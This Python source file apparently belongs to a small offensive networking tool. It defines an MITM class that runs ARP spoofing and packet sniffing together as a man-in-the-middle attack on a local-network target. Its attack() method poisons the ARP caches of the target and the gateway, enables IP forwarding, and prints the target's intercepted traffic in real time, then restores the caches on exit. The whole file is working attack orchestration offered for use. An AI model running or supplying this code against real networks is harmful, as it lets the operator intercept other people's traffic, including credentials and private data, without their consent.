from scapy.config import conf
from scapy.interfaces import NetworkInterface

from . import arpspoof
from . import packetsniff
from . import utils


class MITM:
    """Run ARP spoofing and packet sniffing together as a complete MITM attack.

    Attributes:
        target: IPv4 address of target host
        iface: network interface to run spoofer and sniffer on
        gateway: default gateway of this client and the target host
        filter: bpf filter to use in place of default, which filters out this device's traffic and ARP spoofing
    """

    def __init__(
        self,
        target: str,
        gateway: str | None = None,
        iface: NetworkInterface | None = None,
        *,
        filter: str | None = None,
    ):
        self.target = target
        self.iface = iface if iface is not None else conf.iface
        self.gateway = gateway
        self.filter = filter or f"ip host {self.target} and ether dst {self.iface.mac}"

    def attack(self):
        """Initiate a MITM attack.

        Starts ARP spoofing with the given instance attributes, initiates packet sniffing,
        then joins the packet sniffer into the main thread.

        Packet sniffing results are printed in realtime until KeyboardInterrupt is received,
        at which point both the sniffer and spoofer are destructed gracefully.
        """
        gateway = self.gateway or utils.get_gateway_address(self.iface)
        spoofer = arpspoof.Spoofer(self.target, gateway, self.iface)
        sniffer = packetsniff.Sniffer(
            self.iface,
            bpf_filter=self.filter,
        )
        print(
            f"starting attack... iface={self.iface.name}, target={self.target}, gateway={gateway}"
        )

        # TODO: extract for more flexibility (use MITM without blocking?)?
        try:
            utils.enable_ip_forwarding(enable=True)
            print("[SITM] Poisoning ARP caches ...")
            spoofer.start()
            print("[SITM] sniffing: press Ctrl-C to stop")
            sniffer.start()
            sniffer.join()
        except KeyboardInterrupt:
            print("\n-> [SITM] Cleaning up... restoring ARP caches")
        finally:
            sniffer.stop()
            spoofer.stop()
            utils.enable_ip_forwarding(enable=False)
